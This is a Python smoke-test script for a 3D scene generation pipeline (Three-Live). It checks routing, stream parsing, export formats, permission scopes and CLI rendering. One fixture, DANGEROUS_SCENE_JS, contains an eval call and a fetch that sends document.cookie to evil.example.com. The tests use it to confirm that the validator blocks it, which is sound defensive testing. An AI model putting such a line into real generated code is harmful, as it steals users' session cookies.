"""Smoke checks for the Three-Live 3D spatial scene pipeline, CLI, and export chain.

Usage:
  .venv/bin/python scripts/smoke_three_live.py
"""

from __future__ import annotations

import asyncio
import inspect
import sys
from pathlib import Path
from typing import Any
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from fastapi import BackgroundTasks, HTTPException
from langchain_core.messages import HumanMessage

from app.agents.design_agent import optimize_diagram_design
from app.agents.export_agent import build_export_plan
from app.agents.router import _get_hidden_router_engines, detect_task_from_keywords, router_node
from app.api.routes import StreamingTagParser
from app.api.routes_exports import create_export_job
from app.artifacts.catalog import default_exports_for_engine
from app.core.config import settings
from app.models.diagram import DiagramVersion
from app.services.export_job_service import render_result_for_format, render_result_for_format_async
from app.services.export_renderers import RenderUnsupported, render_export
from app.services.output_repair import repair_output
from app.services.output_validation import validate_output
from app.services.permission_service import DEFAULT_SCOPES, EXPORT_FORMAT_SCOPES, can_export
from app.services.scope_catalog import ADMIN_SCOPES, MEMBER_SCOPES
from app.services.three_live_cli_service import (
    convert_asset,
    is_cli_available,
    render_quad_view,
    validate_scene,
)


VALID_SCENE_JS = """
const ambient = new THREE.AmbientLight(0xffffff, 0.8);
const directional = new THREE.DirectionalLight(0xffffff, 1.1);
directional.position.set(3, 5, 4);
scene.add(ambient, directional);

const box = new THREE.Mesh(
  new THREE.BoxGeometry(1.2, 1.2, 1.2),
  new THREE.MeshStandardMaterial({ color: 0x3b82f6, roughness: 0.4 })
);
box.name = "MainCube";
box.position.set(0, 0.6, 0);
scene.add(box);

camera.position.set(2.5, 2.2, 4.0);
camera.lookAt(0, 0.5, 0);
""".strip()

NO_LIGHT_SCENE_JS = """
const box = new THREE.Mesh(
  new THREE.BoxGeometry(1, 1, 1),
  new THREE.MeshStandardMaterial({ color: 0x10b981 })
);
box.name = "UnlitCube";
scene.add(box);
camera.position.set(2, 2, 3);
""".strip()

DANGEROUS_SCENE_JS = """
eval("console.log('pwn')");
fetch("https://evil.example.com/steal?cookie=" + document.cookie);
const box = new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshStandardMaterial());
scene.add(box);
""".strip()


class _FakeDummyLLM:
    async def ainvoke(self, _messages: Any) -> Any:
        return type("Resp", (), {"content": "general"})()


class _FakeRequest:
    def __init__(self, payload: dict[str, Any], headers: dict[str, str] | None = None) -> None:
        self._payload = payload
        self.headers = headers or {}

    async def json(self) -> dict[str, Any]:
        return self._payload


class _FakeSession:
    def __init__(self, version: DiagramVersion) -> None:
        self._version = version

    async def get(self, model: Any, _pk: str) -> Any:
        if model is DiagramVersion:
            return self._version
        return None


def _make_three_live_parser() -> StreamingTagParser:
    params = inspect.signature(StreamingTagParser.__init__).parameters
    kwargs: dict[str, Any] = {}
    for key in ("engine_type", "engine"):
        if key in params:
            kwargs[key] = "three_live"
            break
    for key in ("extract_json_elements", "extract_elements", "enable_element_extraction", "extract_json", "emit_elements"):
        if key in params:
            kwargs[key] = False
            break
    parser = StreamingTagParser(**kwargs)
    if not kwargs:
        if hasattr(parser, "set_engine"):
            parser.set_engine("three_live")
        elif hasattr(parser, "engine_type"):
            parser.engine_type = "three_live"
    return parser


async def async_main() -> None:
    prev_enabled = settings.ENABLE_THREE_LIVE_CANVAS
    try:
        # 1. 默认关闭不暴露
        settings.ENABLE_THREE_LIVE_CANVAS = False
        assert "three_live" in _get_hidden_router_engines(), "three_live should be hidden when disabled"
        assert detect_task_from_keywords("生成一个3D场景爆炸图", "") is None, "3D keyword must not route when disabled"
        with patch("app.agents.router.create_llm_for_agent", return_value=_FakeDummyLLM()):
            hidden_route = await router_node({"messages": [HumanMessage(content="@3d 画一个立方体")]})
        assert hidden_route["engine_type"] != "three_live", hidden_route

        # 2. 开启后 @3d 与关键词路由
        settings.ENABLE_THREE_LIVE_CANVAS = True
        assert "three_live" not in _get_hidden_router_engines()
        assert detect_task_from_keywords("创建一个3D场景与GLB模型", "") == "scene_3d"
        tag_route = await router_node({"messages": [HumanMessage(content="@3d 画一个机械臂")]})
        assert tag_route["engine_type"] == "three_live", tag_route
        assert tag_route["task_type"] == "scene_3d", tag_route

        # 3. StreamingTagParser 不误发 element
        parser = _make_three_live_parser()
        stream_payload = (
            "<design_concept>3D scene</design_concept>"
            '<code>\nconst cfg = {"x": 1, "y": 2};\n'
            f"{VALID_SCENE_JS}\n"
            "</code>"
        )
        events = parser.feed(stream_payload) + parser.flush()
        element_events = [ev for ev in events if ev.get("type") == "element"]
        assert not element_events, f"StreamingTagParser emitted unexpected element events: {element_events}"
        complete_events = [ev for ev in events if ev.get("type") == "code_complete"]
        assert complete_events and "MainCube" in complete_events[-1]["content"], complete_events

        # 4. 高危安全拦截 ok=False, repairable=False 且不洗白
        danger_validation = validate_output("three_live", DANGEROUS_SCENE_JS)
        assert not danger_validation["ok"], danger_validation
        assert danger_validation["repairable"] is False, danger_validation
        danger_repair = repair_output("three_live", DANGEROUS_SCENE_JS)
        assert not danger_repair["ok"], danger_repair
        assert danger_repair["repaired"] is False, danger_repair

        # 5. 缺光自动补全（Design Agent 补默认光源，且高危代码不被洗白）
        optimized_light, light_rules, light_status = optimize_diagram_design("three_live", NO_LIGHT_SCENE_JS)
        assert light_status == "optimized", (light_status, light_rules)
        assert "three_live.default_lighting" in light_rules, light_rules
        assert any(
            token in optimized_light
            for token in ("AmbientLight", "DirectionalLight", "HemisphereLight")
        ), optimized_light
        _, danger_design_rules, danger_design_status = optimize_diagram_design("three_live", DANGEROUS_SCENE_JS)
        assert danger_design_status == "skipped" and not danger_design_rules, (danger_design_status, danger_design_rules)

        # 6. .js 导出格式与权限 scope 校验
        assert "export:3d" in DEFAULT_SCOPES
        assert "export:3d" in MEMBER_SCOPES
        assert "export:3d" in ADMIN_SCOPES
        assert EXPORT_FORMAT_SCOPES["js"] == "export:basic"
        assert EXPORT_FORMAT_SCOPES["glb"] == "export:3d"
        assert EXPORT_FORMAT_SCOPES["usdz"] == "export:3d"
        assert can_export({"scopes": ["export:basic"]}, "js") is True
        assert can_export({"scopes": ["export:basic"]}, "glb") is False
        assert can_export({"scopes": ["export:3d"]}, "glb") is True

        expected_formats = default_exports_for_engine("three_live")
        assert {"js", "png", "glb", "usdz", "json"}.issubset(set(expected_formats)), expected_formats
        plan = build_export_plan(
            {
                "engine_type": "three_live",
                "task_type": "scene_3d",
                "permission_context": {"scopes": list(DEFAULT_SCOPES)},
            }
        )
        assert plan["preferred_format"] == "js", plan

        version = DiagramVersion(
            tenant_id="local",
            diagram_id="diagram-3d-smoke",
            engine_type="three_live",
            task_type="scene_3d",
            code=VALID_SCENE_JS,
            design_concept="Three-Live smoke scene",
        )
        version.id = "version-3d-smoke"

        js_export = render_export("diagram-3d-smoke", version, "js")
        assert js_export["mime_type"] == "text/javascript; charset=utf-8", js_export
        assert js_export["extension"] == "js", js_export
        assert "MainCube" in js_export["content"].decode("utf-8")

        try:
            render_result_for_format("diagram-3d-smoke", version, "svg")
        except RenderUnsupported:
            pass
        else:
            raise AssertionError("three_live must reject unsupported svg export")

        try:
            await create_export_job(
                diagram_id="diagram-3d-smoke",
                version_id="version-3d-smoke",
                request=_FakeRequest({"format": "svg"}),
                background_tasks=BackgroundTasks(),
                session=_FakeSession(version),
            )
        except HTTPException as exc:
            assert exc.status_code == 400, exc
        else:
            raise AssertionError("routes_exports should reject svg for three_live with HTTP 400")

        # 7. 本机 CLI 可用时真实验证
        if is_cli_available():
            cli_val = await validate_scene(VALID_SCENE_JS)
            assert cli_val["available"] is True and cli_val["ok"] is True, cli_val
            assert cli_val["summary"].get("meshCount", 0) >= 1, cli_val

            quad_bytes, quad_meta = await render_quad_view(VALID_SCENE_JS, width=512, height=512)
            assert quad_bytes.startswith(b"\x89PNG\r\n\x1a\n"), "quad render must be PNG"
            assert quad_meta["view"] == "quad", quad_meta

            glb_bytes, glb_meta = await convert_asset(VALID_SCENE_JS, "glb")
            assert glb_bytes.startswith(b"glTF"), "glb export must start with glTF header"
            assert glb_meta["format"] == "glb", glb_meta

            usdz_bytes, usdz_meta = await convert_asset(VALID_SCENE_JS, "usdz")
            assert usdz_bytes.startswith(b"PK\x03\x04"), "usdz export must be ZIP container"
            assert usdz_meta["format"] == "usdz", usdz_meta

            async_glb = await render_result_for_format_async("diagram-3d-smoke", version, "glb")
            assert async_glb["mime_type"] == "model/gltf-binary"
            assert async_glb["content"].startswith(b"glTF")

            async_png = await render_result_for_format_async("diagram-3d-smoke", version, "png")
            assert async_png["mime_type"] == "image/png"
            assert async_png["metadata"].get("view") == "quad"
            print("OK: three-live smoke + real CLI checks passed")
        else:
            print("OK: three-live smoke passed (CLI binary unavailable on host, real CLI checks skipped)")
    finally:
        settings.ENABLE_THREE_LIVE_CANVAS = prev_enabled


def main() -> None:
    asyncio.run(async_main())


if __name__ == "__main__":
    main()
